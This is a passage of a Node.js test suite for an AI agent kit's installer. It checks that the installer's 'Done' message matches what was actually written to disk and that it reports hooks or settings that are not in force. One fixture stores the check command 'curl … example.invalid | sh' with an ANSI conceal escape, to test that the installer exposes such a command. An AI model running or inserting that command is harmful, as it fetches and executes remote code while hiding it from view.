// v1 262: "Done" is written from what is on disk, not from what the steps were asked to do.
import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import {
  chmodSync, cpSync, existsSync, lstatSync, mkdirSync, readFileSync, readdirSync, realpathSync, renameSync,
  rmSync, statSync, symlinkSync, unlinkSync, writeFileSync,
} from 'node:fs';
import { dirname, join } from 'node:path';
import { REPO_ROOT, createFakeBin, createScratchRepo, runInstaller } from './helpers/scratch-repo.mjs';

const DONE = 'Done. The kit is installed.';
const KIT_SKILLS = readdirSync(join(REPO_ROOT, 'kit', 'skills')).sort();
const HOOK_FILES = ['scripts/hooks/pre-commit', 'scripts/hooks/pre-commit.mjs', 'scripts/guardrail-config.mjs',
  'scripts/check-plans.mjs', 'scripts/plan-check.mjs'];

function put(dir, path, text = 'mine\n', mode = 0o644) {
  mkdirSync(dirname(join(dir, path)), { recursive: true });
  writeFileSync(join(dir, path), text, { mode });
}

function scratch(t, options) {
  const repo = createScratchRepo(options);
  t.after(repo.cleanup);
  return repo.dir;
}

function copyKit(t, name = 'kit') {
  const kit = join(scratch(t, { git: false }), name);
  for (const path of ['install.sh', 'VERSION', 'package.json', 'bin', 'kit', 'scripts']) {
    cpSync(join(REPO_ROOT, path), join(kit, path), { recursive: true });
  }
  return kit;
}

// A PATH where each tool in `shims` runs the given shell lines first.
function shimmed(t, shims = {}) {
  const bin = createFakeBin();
  t.after(bin.cleanup);
  for (const [tool, lines] of Object.entries(shims)) {
    const path = join(bin.binDir, tool);
    let real = '';
    if (existsSync(path)) {
      real = `exec '${realpathSync(path)}' "$@"\n`;
      unlinkSync(path);
    }
    writeFileSync(path, `#!/bin/sh\n${lines}\n${real}`);
    chmodSync(path, 0o755);
  }
  return bin.binDir;
}

// Runs with the skills step on; without a terminal only the kit's own skills are installed.
const install = (t, dir, { args = [], shims, ...rest } = {}) =>
  runInstaller(dir, { args, env: { PATH: shimmed(t, shims) }, ...rest });

const files = (dir) => readdirSync(dir, { recursive: true })
  .filter((path) => path !== '.git' && !path.startsWith('.git/')).sort();

// The entries of the closing list. A run that wrote nothing prints none.
const written = (stdout) => (stdout.match(/^Files and skill folders written \(\d+\):\n((?: {2}.*\n)*)/m)?.[1] ?? '')
  .split('\n').map((line) => line.trim()).filter(Boolean);

// The lines directly above "Done", up to a blank one.
function aboveDone(stdout) {
  const lines = stdout.split('\n');
  const at = lines.indexOf(DONE);
  assert.ok(at > 0, stdout);
  return lines.slice(lines.lastIndexOf('', at) + 1, at);
}

function assertNotDone(result, ...names) {
  assert.notEqual(result.status, 0, result.stdout);
  assert.ok(!result.stdout.includes(DONE), result.stdout);
  assert.doesNotMatch(result.stdout, /Start your harness/);
  for (const name of names) assert.ok(result.stderr.includes(name), `${name} not in:\n${result.stderr}`);
}

function assertDone(result) {
  assert.equal(result.status, 0, result.stderr);
  assert.ok(result.stdout.includes(DONE), result.stdout);
}

describe('the install and its closing agree (v1 262)', () => {
  it('installs the same files from any kit path', (t) => {
    const plain = copyKit(t);
    const link = join(scratch(t, { git: false }), 'link');
    symlinkSync(plain, link);
    const kits = { plain, space: copyKit(t, 'my kit'), 'non-ASCII': copyKit(t, 'küt'), link };
    const PATH = `${shimmed(t)}:${dirname(spawnSync('which', ['bash'], { encoding: 'utf8' }).stdout.trim())}`;
    let expected;
    for (const [name, kit] of Object.entries(kits)) {
      for (const [command, entry] of [['bash', 'install.sh'], [process.execPath, 'bin/herdr-nakama.mjs']]) {
        const dir = scratch(t);
        assertDone(spawnSync(command, [join(kit, entry), dir], { encoding: 'utf8', env: { ...process.env, PATH } }));
        expected ??= files(dir);
        assert.deepEqual(files(dir), expected, `${name}, ${entry}`);
      }
    }
    for (const path of ['AGENTS.md', 'CLAUDE.md', 'docs/agents/staffing.json', '.claude/settings.json']) {
      assert.ok(expected.includes(path), path);
    }
  });

  const silent = (pattern) => `case "$*" in ${pattern}) cat > /dev/null; exit 0 ;; esac`;
  // Each kind the closing answers for, with the one step that writes it made to do nothing.
  const steps = {
    'a kit file': { names: ['scripts/land.mjs'], shims: { cp: 'case "$2" in */scripts/land.mjs) exit 0 ;; esac' } },
    'the section and the import': {
      names: ['AGENTS.md', 'CLAUDE.md'],
      shims: { node: 'case "$1 $2" in *" --check") ;; *merge-instructions.mjs\\ *) exit 0 ;; esac' },
    },
    'the staffing file': { names: ['docs/agents/staffing.json'], shims: { node: silent('*install-adapters.mjs*') } },
    'the settings of a staffed harness': {
      names: ['.claude/settings.json'],
      edit: ['kit/scripts/setup-crew.mjs', 'writeWhole(target, result.text, stamp);', ''],
    },
    'core.hooksPath': {
      names: ['core.hooksPath'], shims: { git: silent('*"config --local core.hooksPath "*') },
    },
    'the kit skills': { names: KIT_SKILLS, shims: { node: silent('*" install "*/kit/skills*') } },
  };
  for (const [kind, { names, shims, edit }] of Object.entries(steps)) {
    it(`no Done when a promised file is missing: ${kind}`, (t) => {
      const dir = scratch(t);
      let installerPath;
      if (edit) {
        const kit = copyKit(t);
        const [file, from, to] = edit;
        const text = readFileSync(join(kit, file), 'utf8');
        assert.ok(text.includes(from));
        writeFileSync(join(kit, file), text.replace(from, to));
        installerPath = join(kit, 'install.sh');
      }
      const result = install(t, dir, { shims, ...(installerPath && { installerPath }) });
      assertNotDone(result, ...names);
      for (const name of names) assert.ok(!written(result.stdout).includes(name), `${name} is listed as written`);
      // The same command with the step working finishes the job.
      assertDone(install(t, dir));
    });
  }

  it('no Done when the check of the install says nothing', (t) => {
    const result = install(t, scratch(t), { shims: { node: silent('*" verify "*') } });
    assertNotDone(result, 'did not finish');
  });

  it('lists as written only what was written', (t) => {
    const dir = scratch(t);
    const missing = ['scripts/land.mjs', 'docs/agents/dispatch.md'];
    const result = install(t, dir, {
      args: ['--list'], shims: { cp: 'case "$2" in */scripts/land.mjs|*/docs/agents/dispatch.md) exit 0 ;; esac' },
    });
    assertNotDone(result, ...missing);
    const list = written(result.stdout);
    assert.ok(list.includes('scripts/dispatch.mjs'), result.stdout);
    for (const path of list) assert.ok(existsSync(join(dir, path)), `${path} is listed and not there`);
    assert.match(result.stdout, new RegExp(`written \\(${list.length}\\):`));
  });
});

describe('skills and the closing (v1 262)', () => {
  it('refusal leaves already installed kit skills intact', (t) => {
    const dir = scratch(t);
    assertDone(install(t, dir));
    const result = install(t, dir, { args: ['--install-matt-skills'], shims: { npx: 'exit 0' } });
    assertNotDone(result, 'Error: unknown option: --install-matt-skills');
    assert.doesNotMatch(result.stderr, /The kit files are installed\./);
    assert.ok(existsSync(join(dir, '.agents/skills/navigator-start/SKILL.md')), 'the kit skills stay');
  });

  it('refusal never invokes a tool or cleans partial outside folders', (t) => {
    const dir = scratch(t);
    put(dir, '.agents/skills/tdd/notes.md');
    const result = install(t, dir, {
      args: ['--install-matt-skills'], shims: { npx: `mkdir -p "$NAKAMA_TARGET/.agents/skills/triage" && echo partial; exit 0` },
    });
    assert.doesNotMatch(result.stdout, /^partial$/m);
    assertNotDone(result, 'Error: unknown option: --install-matt-skills');
    assert.ok(!existsSync(join(dir, '.agents/skills/triage')));
    assert.ok(existsSync(join(dir, '.agents/skills/tdd/notes.md')));
  });

  it('a rerun finishes a half-made kit skill, or names the folder that is in the way', (t) => {
    const dir = scratch(t);
    for (const name of KIT_SKILLS) {
      if (['implement-ticket', 'navigator', 'navigator-start'].includes(name)) continue;
      cpSync(join(REPO_ROOT, 'kit/skills', name), join(dir, '.agents/skills', name), { recursive: true });
      cpSync(join(REPO_ROOT, 'kit/skills', name), join(dir, '.claude/skills', name), { recursive: true });
    }
    // Stopped: a folder with nothing in it, one with the first file, and one without its link.
    mkdirSync(join(dir, '.agents/skills/navigator'), { recursive: true });
    mkdirSync(join(dir, '.claude/skills'), { recursive: true });
    symlinkSync('../../.agents/skills/navigator', join(dir, '.claude/skills/navigator'));
    for (const [skill, file] of [['implement-ticket', 'LICENSE'], ['navigator-start', 'SKILL.md']]) {
      put(dir, `.agents/skills/${skill}/${file}`, readFileSync(join(REPO_ROOT, 'kit/skills', skill, file)));
    }
    const dry = install(t, dir, { args: ['--dry-run', '--list'] });
    const result = install(t, dir, { args: ['--list'] });
    assertDone(result);
    for (const skill of KIT_SKILLS) {
      for (const root of ['.agents', '.claude']) {
        assert.equal(readFileSync(join(dir, root, 'skills', skill, 'SKILL.md'), 'utf8'),
          readFileSync(join(REPO_ROOT, 'kit/skills', skill, 'SKILL.md'), 'utf8'), `${root} ${skill}`);
      }
    }
    assert.ok(existsSync(join(dir, '.agents/skills/implement-ticket/LICENSE')));
    const skills = written(result.stdout).filter((path) => path.includes('/skills/') && path.startsWith('.'));
    assert.deepEqual(skills.sort(), ['.agents/skills/implement-ticket', '.agents/skills/navigator',
      '.claude/skills/implement-ticket', '.claude/skills/navigator-start']);
    for (const path of skills) assert.ok(dry.stdout.includes(`  ${path}\n`), `the dry run does not list ${path}`);

    const other = scratch(t);
    put(other, '.agents/skills/navigator/notes.md');
    assert.match(install(t, other, { args: ['--dry-run'] }).stdout, /\.agents\/skills\/navigator holds no SKILL\.md/);
    const stopped = install(t, other);
    assert.doesNotMatch(install(t, other).stdout, /already present/);
    assertNotDone(stopped, '.agents/skills/navigator holds no SKILL.md', 'These skills are missing: navigator\n');
    assert.deepEqual(readdirSync(join(other, '.agents/skills/navigator')), ['notes.md']);
    rmSync(join(other, '.agents/skills/navigator'), { recursive: true });
    assertDone(install(t, other));
  });

  it('names a kit skill that gave way to the user\'s own', (t) => {
    for (const root of ['.agents', '.claude']) {
      const dir = scratch(t);
      put(dir, `${root}/skills/navigator/SKILL.md`);
      for (const run of ['first', 'second']) {
        const result = install(t, dir);
        assertDone(result);
        const lines = aboveDone(result.stdout);
        assert.equal(lines.length, 1, `${run}: ${lines}`);
        assert.match(lines[0], new RegExp(`^Not in force: .*skill navigator .*\\${root}/skills/navigator`));
      }
      assert.equal(readFileSync(join(dir, root, 'skills/navigator/SKILL.md'), 'utf8'), 'mine\n');
    }
  });

  it('a plain install names nothing above Done', (t) => {
    const dir = scratch(t);
    for (let run = 0; run < 2; run += 1) {
      const result = install(t, dir);
      assertDone(result);
      assert.deepEqual(aboveDone(result.stdout), []);
    }
  });
});

describe('what the user\'s own files keep out (v1 262)', () => {
  it('names the rules a user\'s setting keeps out', (t) => {
    const dir = scratch(t);
    const mine = '{"permissions": [], "hooks": {"SessionStart": null, "PreToolUse": null}}';
    put(dir, '.claude/settings.json', mine);
    const result = install(t, dir);
    assertDone(result);
    assert.doesNotMatch(result.stdout, /already has/);
    const above = aboveDone(result.stdout).join('\n');
    assert.match(above, /^Not in force: .*\.claude\/settings\.json.*permissions, hooks\.SessionStart, hooks\.PreToolUse/);
    assert.equal(readFileSync(join(dir, '.claude/settings.json'), 'utf8'), mine);
    assert.ok(!written(result.stdout).includes('.claude/settings.json'));
  });

  it('merges the rest and still names what one setting keeps out', (t) => {
    const dir = scratch(t);
    put(dir, '.claude/settings.json', '{"permissions": {"deny": "none"}}');
    const result = install(t, dir);
    assertDone(result);
    const above = aboveDone(result.stdout).join('\n');
    assert.match(above, /\.claude\/settings\.json.*permissions\.deny/);
    assert.doesNotMatch(above, /PreToolUse|permissions\.ask/);
    const settings = JSON.parse(readFileSync(join(dir, '.claude/settings.json'), 'utf8'));
    assert.equal(settings.permissions.deny, 'none');
    assert.ok(settings.permissions.ask.length > 0 && settings.hooks.PreToolUse.length > 0);
    assert.ok(written(result.stdout).includes('.claude/settings.json'));
  });

  it('names the switch that turns every hook off, and leaves it on (v1 309)', (t) => {
    const dir = scratch(t);
    // With a byte-order mark, as some editors write one.
    put(dir, '.claude/settings.json', '\uFEFF{"disableAllHooks": true}');
    // The second run has nothing to merge and still says it.
    for (let run = 0; run < 2; run += 1) {
      const result = install(t, dir);
      assertDone(result);
      const above = aboveDone(result.stdout);
      assert.equal(above.length, 1, result.stdout);
      assert.match(above[0], /^Not in force: .*\.claude\/settings\.json.*command-shape hook.*"disableAllHooks": true.*remove/);
      const settings = JSON.parse(readFileSync(join(dir, '.claude/settings.json'), 'utf8').replace(/^\uFEFF/, ''));
      assert.equal(settings.disableAllHooks, true);
      assert.ok(settings.hooks.PreToolUse.length > 0);
    }
    const crew = spawnSync(process.execPath, ['scripts/setup-crew.mjs', '--dry-run'],
      { cwd: dir, encoding: 'utf8', env: { ...process.env, PATH: shimmed(t) } });
    assert.equal(crew.status, 0, crew.stderr);
    assert.match(crew.stdout, /^not in force in \.claude\/settings\.json: .*"disableAllHooks": true/m);
  });

  it('says nothing about the hook switch when it is off (v1 309)', (t) => {
    const dir = scratch(t);
    put(dir, '.claude/settings.json', '{"disableAllHooks": false}');
    const result = install(t, dir);
    assertDone(result);
    assert.deepEqual(aboveDone(result.stdout), []);
  });

  it('names a settings file it could not read and a document of the user\'s own', (t) => {
    const dir = scratch(t);
    put(dir, '.claude/settings.json', '{ oops');
    put(dir, 'docs/agents/issue-tracker.md');
    const result = install(t, dir);
    assertDone(result);
    const above = aboveDone(result.stdout).join('\n');
    assert.match(above, /\.claude\/settings\.json.*not valid JSON/);
    assert.match(above, /docs\/agents\/issue-tracker\.md/);
  });
});

describe('a kit section Codex does not read whole (v1 302)', () => {
  const LIMIT = 32768;
  const SECTION = readFileSync(join(REPO_ROOT, 'kit/AGENTS.md'), 'utf8').trimEnd();
  const OLD_SECTION = SECTION.replace('### Workflow', '### Old workflow');
  assert.notEqual(OLD_SECTION, SECTION);
  // The user's text, `bytes` long and ending in a blank line, so the section follows with no gap added.
  // The two-byte letters make a count of characters come out too low.
  const mine = (bytes) => {
    const head = `# Mine\n${'é'.repeat(5000)}\n`;
    return `${head}${'x'.repeat(bytes - Buffer.byteLength(head) - 2)}\n\n`;
  };
  const fits = LIMIT - Buffer.byteLength(SECTION);
  const agents = (dir) => readFileSync(join(dir, 'AGENTS.md'), 'utf8');

  function assertNamed(result) {
    assertDone(result);
    const lines = aboveDone(result.stdout);
    assert.equal(lines.length, 1, result.stdout);
    assert.match(lines[0], /^Not in force: the kit's section of AGENTS\.md .*Codex's default limit of 32768 bytes/);
    assert.match(lines[0], /move the section up, shorten the file or raise project_doc_max_bytes/);
  }

  it('names a section that ends past the limit, by one byte or by many', (t) => {
    for (const bytes of [fits + 1, 40_000]) {
      const dir = scratch(t);
      put(dir, 'AGENTS.md', mine(bytes));
      assertNamed(install(t, dir));
      assert.equal(agents(dir), `${mine(bytes)}${SECTION}\n`);
    }
  });

  it('names it on an upgrade and on a rerun that changes nothing', (t) => {
    const dir = scratch(t);
    put(dir, 'AGENTS.md', `${mine(40_000)}${OLD_SECTION}\n\nMy last rule.\n`);
    for (let run = 0; run < 2; run += 1) {
      assertNamed(install(t, dir));
      assert.equal(agents(dir), `${mine(40_000)}${SECTION}\n\nMy last rule.\n`);
    }
  });

  // Guard: passes before v1 302 too.
  it('names nothing when the section ends within the limit, however long the file is', (t) => {
    const cases = [
      [mine(fits), `${mine(fits)}${SECTION}\n`],
      [`${OLD_SECTION}\n\n${mine(40_000)}`, `${SECTION}\n\n${mine(40_000)}`],
    ];
    for (const [before, after] of cases) {
      const dir = scratch(t);
      put(dir, 'AGENTS.md', before);
      const result = install(t, dir);
      assertDone(result);
      assert.deepEqual(aboveDone(result.stdout), []);
      assert.equal(agents(dir), after);
    }
  });
});

// What hides AGENTS.md was read from codex-cli 0.179.0 (codex debug prompt-input): any file of that
// name, also an empty or linked one, and a link to itself; not a folder and not a link to nothing.
describe('an AGENTS.override.md that hides the kit\'s section from Codex (v1 348)', () => {
  const OVERRIDE = 'AGENTS.override.md';
  const SECTION = readFileSync(join(REPO_ROOT, 'kit/AGENTS.md'), 'utf8').trimEnd();

  function assertNamed(result) {
    assertDone(result);
    const lines = aboveDone(result.stdout);
    assert.equal(lines.length, 1, result.stdout);
    assert.match(lines[0], /^Not in force: the kit's section of AGENTS\.md .*Codex reads AGENTS\.override\.md instead/);
    assert.match(lines[0], /copy the section to the top of AGENTS\.override\.md, or move that file away/);
  }

  it('names the file, Codex and the way out, on a first run and on a rerun', (t) => {
    const dir = scratch(t);
    put(dir, OVERRIDE, '# Mine\n');
    for (let run = 0; run < 2; run += 1) {
      assertNamed(install(t, dir));
      assert.equal(readFileSync(join(dir, OVERRIDE), 'utf8'), '# Mine\n');
    }
  });

  it('names an empty file, a linked one and a link to itself, and gives one line when AGENTS.md is too long as well', (t) => {
    const empty = scratch(t);
    put(empty, OVERRIDE, '');
    put(empty, 'AGENTS.md', `${'x'.repeat(40_000)}\n`);
    assertNamed(install(t, empty));
    const linked = scratch(t);
    put(linked, 'docs/rules.md');
    symlinkSync('docs/rules.md', join(linked, OVERRIDE));
    assertNamed(install(t, linked));
    const loop = scratch(t);
    symlinkSync(OVERRIDE, join(loop, OVERRIDE));
    assertNamed(install(t, loop));
  });

  it('names an override whose copy of the section is old or past the limit', (t) => {
    for (const text of [SECTION.replace('### Workflow', '### Old workflow'), `${'x'.repeat(32_768)}\n${SECTION}`]) {
      const dir = scratch(t);
      put(dir, OVERRIDE, text);
      assertNamed(install(t, dir));
    }
  });

  // Guard: passes before v1 348 too.
  it('names nothing without the file, or when Codex still gets the section', (t) => {
    const cases = [
      () => {},
      (dir) => mkdirSync(join(dir, OVERRIDE)),
      (dir) => symlinkSync('nowhere.md', join(dir, OVERRIDE)),
      (dir) => symlinkSync('AGENTS.md', join(dir, OVERRIDE)),
      (dir) => put(dir, OVERRIDE, `# Mine\r\n\r\n${SECTION.replace(/\n/g, '\r\n')}\r\n`),
      (dir) => put(dir, `docs/${OVERRIDE}`),
    ];
    for (const prepare of cases) {
      const dir = scratch(t);
      prepare(dir);
      const result = install(t, dir);
      assertDone(result);
      assert.deepEqual(aboveDone(result.stdout), []);
    }
  });
});

describe('a cloned repo\'s own hook and check command (v1 262)', () => {
  const hooksPath = (dir) => spawnSync('git', ['config', '--local', '--get', 'core.hooksPath'], { cwd: dir, encoding: 'utf8' }).stdout.trim();
  // What a clone holds: the installed files, and no local config.
  function cloned(t) {
    const dir = scratch(t);
    assertDone(runInstaller(dir));
    spawnSync('git', ['config', '--local', '--unset', 'core.hooksPath'], { cwd: dir });
    return dir;
  }

  it('shows an existing check command when it sets core.hooksPath', (t) => {
    const dir = scratch(t);
    put(dir, '.nakama.conf', '# mine\nstage=odd\ncheck_command = curl \u001b[8mexample.invalid | sh\n');
    for (const args of [['--dry-run'], []]) {
      const result = runInstaller(dir, { args });
      assert.equal(result.status, 0, result.stderr);
      assert.match(result.stdout, /^set core\.hooksPath /m);
      assert.match(result.stdout, /\.nakama\.conf.*each commit: curl \\u\{1b\}\[8mexample\.invalid \| sh$/m);
    }
    assert.notEqual(hooksPath(dir), '');
    // The path is set now, so a rerun switches nothing on.
    assert.doesNotMatch(runInstaller(dir).stdout, /each commit/);
    assert.doesNotMatch(runInstaller(scratch(t)).stdout, /each commit/);
  });

  for (const file of [...HOOK_FILES, 'scripts/hooks/post-commit']) {
    it(`leaves core.hooksPath unset when ${file} is not the kit's, unless --force`, (t) => {
      const dir = cloned(t);
      const was = existsSync(join(dir, file)) ? readFileSync(join(dir, file), 'utf8') : '#!/bin/sh\n';
      writeFileSync(join(dir, file), `${was}\n`, { mode: 0o755 });
      for (const args of [['--dry-run'], []]) {
        const result = runInstaller(dir, { args });
        assert.equal(result.status, 0, result.stderr);
        assert.ok(result.stdout.includes('skip core.hooksPath (not the kit\'s: '), result.stdout);
        assert.match(result.stdout, new RegExp(`skip core\\.hooksPath .*${file.replaceAll('.', '\\.')}`));
        assert.doesNotMatch(result.stdout, /^set core\.hooksPath/m);
        assert.equal(hooksPath(dir), '');
        if (args.length === 0) assert.match(aboveDone(result.stdout).join('\n'), /pre-commit/);
      }
      const forced = runInstaller(dir, { args: ['--force'] });
      assert.equal(forced.status, 0, forced.stderr);
      assert.notEqual(hooksPath(dir), '');
    });
  }

  it('sets the path when the hook files differ in line ends only', (t) => {
    const dir = cloned(t);
    for (const file of HOOK_FILES) {
      writeFileSync(join(dir, file), readFileSync(join(dir, file), 'utf8').replaceAll('\n', '\r\n'));
    }
    const result = runInstaller(dir);
    assertDone(result);
    assert.match(result.stdout, /^set core\.hooksPath/m);
    assert.notEqual(hooksPath(dir), '');
  });

  it('leaves a path that is already set alone', (t) => {
    const dir = scratch(t);
    assertDone(runInstaller(dir));
    const path = hooksPath(dir);
    writeFileSync(join(dir, HOOK_FILES[0]), '#!/bin/sh\nexit 0\n');
    const result = runInstaller(dir);
    assertDone(result);
    assert.equal(hooksPath(dir), path);
  });

  it('compares every file the hook runs', () => {
    const seen = new Set(['hooks/pre-commit', 'hooks/pre-commit.mjs']);
    for (const file of seen) {
      const text = readFileSync(join(REPO_ROOT, 'kit/scripts', file), 'utf8');
      for (const [, path] of text.matchAll(/from '(\.[^']+)'/g)) seen.add(join(dirname(file), path));
      for (const [, name] of text.matchAll(/hooksDir, '\.\.', '([^']+)'/g)) seen.add(name);
    }
    assert.deepEqual([...seen].map((file) => `scripts/${file}`).sort(), [...HOOK_FILES].sort());
    assert.ok(lstatSync(join(REPO_ROOT, 'kit/scripts/hooks/pre-commit')).isFile());
  });
});

describe('a commit hook that Git ignores (v1 345)', () => {
  const HOOK = 'scripts/hooks/pre-commit';
  const env = { ...process.env, GIT_CONFIG_NOSYSTEM: '1' };
  const git = (dir, ...args) => {
    const result = spawnSync('git', args, { cwd: dir, encoding: 'utf8', env });
    assert.equal(result.status, 0, result.stderr);
    return result.stdout.trim();
  };
  const identify = (dir) => {
    git(dir, 'config', 'user.name', 'Test');
    git(dir, 'config', 'user.email', 'test@example.com');
  };
  const commit = (dir) => spawnSync('git', ['commit', '-q', '--allow-empty', '-m', 'x'], { cwd: dir, encoding: 'utf8', env });
  const mode = (dir) => statSync(join(dir, HOOK)).mode & 0o777;
  const state = (dir) => [mode(dir), readFileSync(join(dir, '.git/config'), 'utf8'),
    files(dir).map((path) => [path, lstatSync(join(dir, path)).mtimeMs])];

  // An installed repo with a check that always fails and a hook without its execute bit.
  function ignored(t) {
    const dir = scratch(t);
    identify(dir);
    assertDone(runInstaller(dir));
    put(dir, '.nakama.conf', 'check_command=false\n');
    chmodSync(join(dir, HOOK), 0o644);
    return dir;
  }
  function assertRefused(dir) {
    const result = commit(dir);
    assert.notEqual(result.status, 0, 'the commit went through');
    assert.match(result.stderr, /check command `false`/);
  }
  // The dry run says it and changes nothing; the real run says it, and again above "Done".
  function assertSaid(dir, path, args = []) {
    const before = state(dir);
    const dry = runInstaller(dir, { args: ['--dry-run', ...args] });
    assert.equal(dry.status, 0, dry.stderr);
    assert.deepEqual(state(dir), before);
    const real = runInstaller(dir, { args });
    assertDone(real);
    for (const { stdout } of [dry, real]) {
      assert.match(stdout, /^warning: .*commits are not checked/m);
      assert.ok(stdout.split('\n').some((line) => line.startsWith('warning: ') && line.includes(path)), stdout);
      assert.doesNotMatch(stdout, /^chmod \+x /m);
    }
    const above = aboveDone(real.stdout);
    assert.equal(above.length, 1, real.stdout);
    assert.match(above[0], /^Not in force: .*commits are not checked/);
    assert.ok(above[0].includes(path), above[0]);
  }

  it('makes the unchanged hook of a clone executable, and a failing check refuses a commit', (t) => {
    const origin = ignored(t);
    git(origin, 'config', 'core.hooksPath', '/dev/null');
    git(origin, 'add', '-A');
    git(origin, 'update-index', '--chmod=-x', HOOK);
    git(origin, 'commit', '-q', '-m', 'installed');
    const dir = join(scratch(t, { git: false }), 'clone');
    git(origin, 'clone', '-q', origin, dir);
    identify(dir);
    git(dir, 'config', 'core.fileMode', 'false');
    assert.equal(mode(dir) & 0o111, 0);

    const before = state(dir);
    const dry = runInstaller(dir, { args: ['--dry-run'] });
    assert.equal(dry.status, 0, dry.stderr);
    assert.match(dry.stdout, /^chmod \+x scripts\/hooks\/pre-commit /m);
    assert.match(dry.stdout, /^Would write \(\d+\):\n(?: {2}.*\n)*? {2}scripts\/hooks\/pre-commit$/m);
    assert.doesNotMatch(dry.stdout, /not checked/);
    assert.deepEqual(state(dir), before);

    const result = runInstaller(dir);
    assertDone(result);
    assert.match(result.stdout, /^chmod \+x scripts\/hooks\/pre-commit /m);
    assert.ok(written(result.stdout).includes(HOOK), result.stdout);
    assert.deepEqual(aboveDone(result.stdout), []);
    assertRefused(dir);
    assert.match(runInstaller(dir).stdout, /Nothing changed/);
  });

  it('does so when core.hooksPath is already set, and when the run replaces the hook', (t) => {
    const same = ignored(t);
    assert.equal(commit(same).status, 0, 'Git ignores the hook');
    assertDone(runInstaller(same));
    assertRefused(same);

    const edited = ignored(t);
    writeFileSync(join(edited, HOOK), '#!/bin/sh\nexit 0\n');
    const forced = runInstaller(edited, { args: ['--force'] });
    assertDone(forced);
    assert.equal(written(forced.stdout).filter((path) => path === HOOK).length, 1, forced.stdout);
    assertRefused(edited);
  });

  it('leaves an edited hook alone and says that commits are not checked', (t) => {
    const dir = ignored(t);
    const text = '#!/bin/sh\n# mine\nexit 0\n';
    writeFileSync(join(dir, HOOK), text);
    assertSaid(dir, join(realpathSync(dir), HOOK));
    assert.equal(mode(dir), 0o644);
    assert.equal(readFileSync(join(dir, HOOK), 'utf8'), text);
  });

  it('does not change the mode of a file behind a link, and says so', (t) => {
    const dir = ignored(t);
    const real = join(scratch(t, { git: false }), 'shared');
    renameSync(join(dir, HOOK), real);
    symlinkSync(real, join(dir, HOOK));
    assertSaid(dir, join(realpathSync(dir), HOOK));
    assert.equal(statSync(real).mode & 0o111, 0);
  });

  it('says so when the mode could not be changed', (t) => {
    const dir = ignored(t);
    const result = install(t, dir, { shims: { chmod: 'exit 1' } });
    assertDone(result);
    assert.match(aboveDone(result.stdout).join('\n'), /^Not in force: .*commits are not checked.*pre-commit/);
    assert.ok(!written(result.stdout).includes(HOOK), result.stdout);
  });

  it('a linked worktree names the main checkout\'s hook and leaves it alone', (t) => {
    const dir = ignored(t);
    chmodSync(join(dir, HOOK), 0o755);
    git(dir, 'add', '-A');
    git(dir, '-c', 'core.hooksPath=/dev/null', 'commit', '-q', '-m', 'installed');
    const wt = join(scratch(t, { git: false }), 'wt');
    git(dir, 'worktree', 'add', '-q', '-b', 'side', wt);
    chmodSync(join(dir, HOOK), 0o644);
    const path = join(realpathSync(dir), HOOK);
    for (const set of [true, false]) {
      if (!set) git(dir, 'config', '--local', '--unset', 'core.hooksPath');
      const result = runInstaller(wt);
      assertDone(result);
      const above = aboveDone(result.stdout);
      assert.equal(above.length, 1, result.stdout);
      assert.match(above[0], /^Not in force: .*commits are not checked.*not executable/);
      assert.ok(above[0].includes(path), above[0]);
      assert.doesNotMatch(result.stdout, /has no scripts\/hooks\/pre-commit/);
      assert.equal(mode(dir), 0o644);
    }
  });
});

describe('core.hooksPath is the kit\'s and the hook there is not current (v1 346)', () => {
  const MODULE = 'scripts/hooks/pre-commit.mjs';
  const env = { ...process.env, GIT_CONFIG_NOSYSTEM: '1' };
  const git = (dir, ...args) => {
    const result = spawnSync('git', args, { cwd: dir, encoding: 'utf8', env });
    assert.equal(result.status, 0, result.stderr);
    return result.stdout.trim();
  };

  // The kit is committed on `kit`, core.hooksPath is set, and `wt` is a linked worktree of that
  // branch. The main checkout is on `bare`, which has no kit.
  function withWorktree(t) {
    const main = scratch(t);
    git(main, 'config', 'user.name', 'Test');
    git(main, 'config', 'user.email', 'test@example.com');
    git(main, 'commit', '-q', '--allow-empty', '-m', 'start');
    git(main, 'branch', 'bare');
    git(main, 'checkout', '-q', '-b', 'kit');
    assertDone(runInstaller(main));
    git(main, 'add', '-A');
    git(main, '-c', 'core.hooksPath=/dev/null', 'commit', '-q', '-m', 'installed');
    git(main, 'checkout', '-q', 'bare');
    const wt = join(scratch(t, { git: false }), 'wt');
    git(main, 'worktree', 'add', '-q', wt, 'kit');
    return { main, wt };
  }
  const makeOld = (dir) => {
    const text = readFileSync(join(dir, MODULE), 'utf8');
    assert.ok(text.includes('nakama-hook: config-from-main'));
    writeFileSync(join(dir, MODULE), text.replace('nakama-hook: config-from-main', 'older'));
  };
  // Both runs warn, and the real one says it once more above "Done".
  function assertSaid(dir, pattern, path) {
    const dry = runInstaller(dir, { args: ['--dry-run'] });
    assert.equal(dry.status, 0, dry.stderr);
    const real = runInstaller(dir);
    assertDone(real);
    for (const { stdout } of [dry, real]) {
      assert.match(stdout, /^skip core\.hooksPath \(already /m);
      const warnings = stdout.split('\n').filter((line) => line.startsWith('warning: '));
      assert.equal(warnings.length, 1, stdout);
      assert.match(warnings[0], pattern);
      assert.ok(warnings[0].includes(path), warnings[0]);
    }
    const above = aboveDone(real.stdout);
    assert.equal(above.length, 1, real.stdout);
    assert.match(above[0], /^Not in force: the kit's .*pre-commit hook/);
    assert.match(above[0], pattern);
    assert.ok(above[0].includes(path), above[0]);
  }

  it('says that the main checkout has no hook', (t) => {
    const { main, wt } = withWorktree(t);
    assertSaid(wt, /commits are not checked.*not there: /, join(realpathSync(main), 'scripts/hooks/pre-commit'));
  });

  it('says that the main checkout\'s hook module is old or missing', (t) => {
    const { main, wt } = withWorktree(t);
    git(main, 'checkout', '-q', '--detach', 'kit');
    const path = join(realpathSync(main), MODULE);
    makeOld(main);
    const old = readFileSync(path, 'utf8');
    assertSaid(wt, /missing or from an older kit: /, path);
    assert.equal(readFileSync(path, 'utf8'), old);
    rmSync(path);
    assertSaid(wt, /missing or from an older kit: /, path);
  });

  it('says so in the main checkout when an edited module stays, and not when the run replaces it', (t) => {
    const dir = scratch(t);
    assertDone(runInstaller(dir));
    makeOld(dir);
    assertSaid(dir, /missing or from an older kit: /, join(realpathSync(dir), MODULE));
    for (const args of [['--dry-run', '--force'], ['--force']]) {
      const result = runInstaller(dir, { args });
      assert.equal(result.status, 0, result.stderr);
      assert.doesNotMatch(result.stdout, /^(warning|Not in force): /m);
    }
  });

  // Guard: passes before v1 346 too.
